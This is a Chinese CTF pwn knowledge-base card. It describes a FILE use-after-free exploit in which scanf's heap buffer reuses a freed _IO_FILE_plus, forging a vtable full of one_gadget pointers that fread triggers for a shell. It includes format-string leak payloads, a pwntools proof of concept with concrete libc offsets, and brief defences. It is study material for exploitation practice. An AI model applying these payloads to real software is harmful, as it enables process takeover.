---
id: ctf-pwn-fopen-fclose-file-uaf-scanf-reuse-fake-vtable-onegadget
title: fopen/fclose 后 FILE* 未清空的堆 UAF：scanf("%1000s") 大堆缓冲复用 FILE 块伪造 _IO_FILE_plus，vtable 指向堆上 one_gadget 数组，fread 触发
type: scenario
domain: ctf
path: ctf/pwn
technique: fopen-fclose-file-uaf-scanf-reuse-fake-vtable-onegadget
tags:
- ctf
- pwn
- heap
- uaf
- fsop
- io-file
- vtable
- one-gadget
- scanf
- fopen
- fclose
- format-string
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1392
  verified_at: '2026-12-19T18:58:47+08:00'
  notes: 已对照原文 exp 核对：printf_chk 格式串 %p*393+hello1+%p*12+hello2 泄漏 elf/libc（elf=addr1-0x2020B0、libc=addr2-0x20830）、%s 解引用 elf+0x2020A0 泄 heap、_lock=heap+0x2000、vtable=heap+0xe0、vtable=p64(0)+p64(one)*0x20（one=libc+0xf1147）、经 scanf("%1000s") 大堆缓冲写回 fclose 后未清空的 FILE 块并在 fread 触发，均与原文 exp 一致。审阅时修正了 PoC 注释中“glibc >= 2.24 布局含 _wide_data”的不准确表述（该 64 位 _IO_FILE 布局 2.23 已有，0xf1147 亦为 libc 2.23 常见 one_gadget），已同步草稿。dedup 复跑仅命中自身（trigram 1.0）。
url: /docs/ctf/pwn/ctf-pwn-fopen-fclose-file-uaf-scanf-reuse-fake-vtable-onegadget/
draft: false
kb_aliases:
- fopen fclose FILE UAF
- fclose 后指针未清空
- scanf 复用 FILE 结构体
- 伪造 _IO_FILE_plus 堆上 vtable
- vtable 指向 one_gadget 数组
- printf_chk 泄漏 elf libc heap
---

## 一句话结论

程序中 `fopen` 分配的 `_IO_FILE_plus` 在 `fclose` 被释放、但保存的 FILE* 指针未清空（UAF）时，可把攻击者输入写回这块已释放内存：`scanf("%1000s")` 会先在堆上 malloc 约 1000 字节的大缓冲区来存放输入，有机会复用刚释放的 FILE 块，从而用输入伪造整个 FILE 结构体——`_lock` 指向可写地址、`vtable` 指向堆上 `heap+0xe0` 的“全 one_gadget 槽位数组”，随后对该流调用 `fread` 即经 vtable 槽调到 one_gadget 拿 shell；程序中的 `printf_chk` 可控格式化串则先用来泄漏 elf/libc/heap 三个地址。

## 原理

- **FILE 堆 UAF**：`fopen` 会在堆上分配 `_IO_FILE_plus`；`fclose` 释放该块后若程序保存的 FILE* 未清空，之后再对该指针调用 `fread`/`fwrite` 等 IO 函数就是在用已释放结构体（UAF）。
- **`scanf("%1000s")` 的大堆缓冲复用**：glibc 的 `%s` 转换先按宽度在堆上分配临时缓冲区存输入再拷贝，1000 字节量级的分配与刚释放的 FILE 块尺寸相近、分配顺序合适时会落到同一块；攻击者输入的整段字符串因此直接被写进“回收的 FILE 结构体”，等价于用输入整体伪造 FILE。
- **伪造 `_IO_FILE_plus` 的关键字段**：`vtable = heap + 0xe0` 指向输入数据内部的数组，该数组为 `p64(0) + p64(one_gadget) * 0x20`——跳过第 0 槽后所有 vtable 槽都是 one_gadget 地址；`_lock = heap + 0x2000` 指向可写地址（避免 FILE 加锁时崩溃）；其余字段与 `_flags` 按 64 位 `_IO_FILE_plus` 模板清零。
- **为什么能调到**：`fread → _IO_sgetn → vtable->__xsgetn`（表内偏移 0x40 附近，按 glibc 版本）会直接取 vtable 槽函数指针调用；glibc ≤2.23 无 `_IO_vtable_check`，vtable 指向堆不会被拒。只要该槽是 one_gadget，调用即命中执行（寄存器/栈需满足 one_gadget 约束，按 libc 版本挑偏移，原文 0xf1147）。
- **地址泄漏 1（格式串）**：程序把 `%p` 格式串交给 `printf_chk`：发送 `%p*393 + "hello1" + %p*12 + "hello2" + %p`，输出里 `hello1`/`hello2` 后的 14 字节十六进制即栈上泄漏的 elf 与 libc 指针（`elf = addr1 - 0x2020B0`、`libc_base = addr2 - 0x20830`，偏移按本题 libc/elf）。
- **地址泄漏 2（%s 解引用全局堆指针）**：`"%p...1111%s" + p64(elf + 0x2020A0)` 让 `%s` 把某全局指针（指向堆缓冲的指针）当字符串打印，读到子串即堆地址（`u64(recv(6).ljust(8,b'\x00'))`）——vtable/`_lock` 要落在已知堆地址上。
- **前提与边界**：依赖 glibc 无 vtable 校验（≤2.23）；若为 2.24+ 需改用 `_IO_str_jumps` 等合法段内错位表；scanf 的实际分配大小与 FILE 块能否复用需按题目布局和调试确认。

## 触发条件

- 程序调用 `fopen`/`fclose` 且 `fclose` 后保存的 FILE* 未清空，之后仍能对该（悬空）指针触发 `fread` 等走 vtable 的 IO 函数。
- 存在 `scanf("%1000s")` 这类按大宽度 `%s` 先做堆分配、随后把输入写回的入口，且该分配能落到被释放 FILE 块上。
- glibc ≤ 2.23（无 `_IO_vtable_check`），或目标 glibc 有可用的 vtable 绕法。
- 存在可泄漏 elf/libc/heap 的格式化串（原文 `printf_chk`），或题目提供其它泄漏。

## 利用步骤

1. 用格式串泄漏：发送 `%p*393 + hello1 + %p*12 + hello2 + %p` 的字符串，读取 `hello1`/`hello2` 后各 14 字节指针，算出 elf 基址与 libc 基址（`libc.address = addr2 - 0x20830`）。
2. 再发 `"%p%p%p%p%p%p%p%p%p1111%s" + p64(elf + 0x2020A0)`，`%s` 打印某全局指针所指的堆字符串内容，取前 6 字节还原 heap 地址。
3. 构造假 `_IO_FILE_plus`：`_lock = heap + 0x2000`、`vtable = heap + 0xe0`，按模板 `tostr()` 序列化；在其后接 vtable 数组 `p64(0) + p64(one_gadget) * 0x20`（`one = libc_base + 0xf1147`）。
4. 把 `fake + vtable 数组` 作为那次 `scanf("%1000s")` 的输入发送，让大堆缓冲写进被释放的 FILE 块。
5. 触发 `fread` 路径（原文菜单选项 `0` 后程序对该流做 `fread`）：vtable 槽被调用到 one_gadget，拿 shell。

## PoC

```python
from pwn import *

# 1) printf_chk 格式串泄漏 elf 与 libc（两个 marker 后各 14 字节）
payload = "%p"*393 + "hello1" + "%p"*12 + "hello2" + "%p"
# addr1 = int(recvuntil("hello1") 后 14 字节,16); addr2 同理
# elf = addr1 - 0x2020B0; libc.address = addr2 - 0x20830

# 2) %s 解引用 elf+0x2020A0 处的全局指针（堆指针）泄漏 heap
payload = "%p%p%p%p%p%p%p%p%p1111%s" + p64(elf + 0x2020A0)
# heap = u64(recvuntil("1111") 后 recv(6).ljust(8, b"\x00"))

# 3) 伪造 _IO_FILE_plus：_lock 可写、vtable 指向堆上全 one_gadget 数组
one = 0xf1147 + libc.address
file = _IO_FILE_plus()
file._lock = heap + 0x2000
file.vtable = heap + 0xe0
fake = file.tostr()
vtable = p64(0x00) + p64(one) * 0x20

# 4) 经 scanf("%1000s") 把 fake + vtable 写入被 fclose 释放的 FILE 块，再触发 fread
sendline(fake + vtable)
sendline("0")
```

```text
# 原 exp 中 _IO_FILE_plus 序列化模板要点（64 位 _IO_FILE 布局含 _offset/_codecvt/_wide_data/_freeres_list/__pad5/_mode/_unused2 等字段）：
# _flags=0xfbad2887, 其余指针 0, _fileno/_flags2/_old_offset=0,
# _lock, _offset, _codecvt, _wide_data, _freeres_list, _freeres_buf, __pad5, _mode, _unused2, vtable
```

## 变体与关联

- `_IO_FILE_plus` 的 vtable 偏移（fp+0xd8）、槽位映射与 `system(fp)` 基础见 [[binary-pwn-heap-io-file-vtable-hijack-fake-vtable-io-jump-t]]；本卡特征是把 **fopen/fclose 的 FILE 做成 UAF、scanf 大堆缓冲复用 FILE 块** 来写伪造结构，并用堆上全 one_gadget vtable 直接命中 one_gadget。
- 释放后不置空的通用 UAF 复用见 [[binary-pwn-heap-uaf-function-pointer-hijack]]；`scanf` 交互相关同类见 [[ctf-pwn-stdin-fileno-redirect-scanf-open-flag]]。
- glibc 2.24+ 有 `_IO_vtable_check` 时堆上 vtable 会被拒，需要 `_IO_str_jumps` 等错位合法表变体（如 [[binary-pwn-heap-io-str-jumps-finish-free-buffer-system]]）。
- 若 scanf 的大缓冲没复用 FILE 块，可改找其它可把伪造结构写回该块的输入路径（同尺寸分配、菜单 add 等）。

## 检测与防御

- 防御（题外/工程侧）：`fclose` 后立即把 FILE* 置 NULL；不要把已关闭流留给后续路径；使用 `freopen`/重新打开；对 scanf 使用定长 `%Ns` 并限制缓冲。
- 检测/分析侧：glibc 无 vtable 校验环境下，FILE->vtable 指向堆（非 `__libc_IO_vtables`）即异常；`_lock` 指向堆外/奇怪地址；vtable 槽全是同一 one_gadget；`%s` 宽输入随后紧接 `fread`。
- 复现：gdb 在 `fclose` 返回后对 FILE 块下 watchpoint，确认 `scanf` 分配是否命中该地址；用 `libc.symbols` 校正 `0x20830`/`0xf1147` 等偏移。
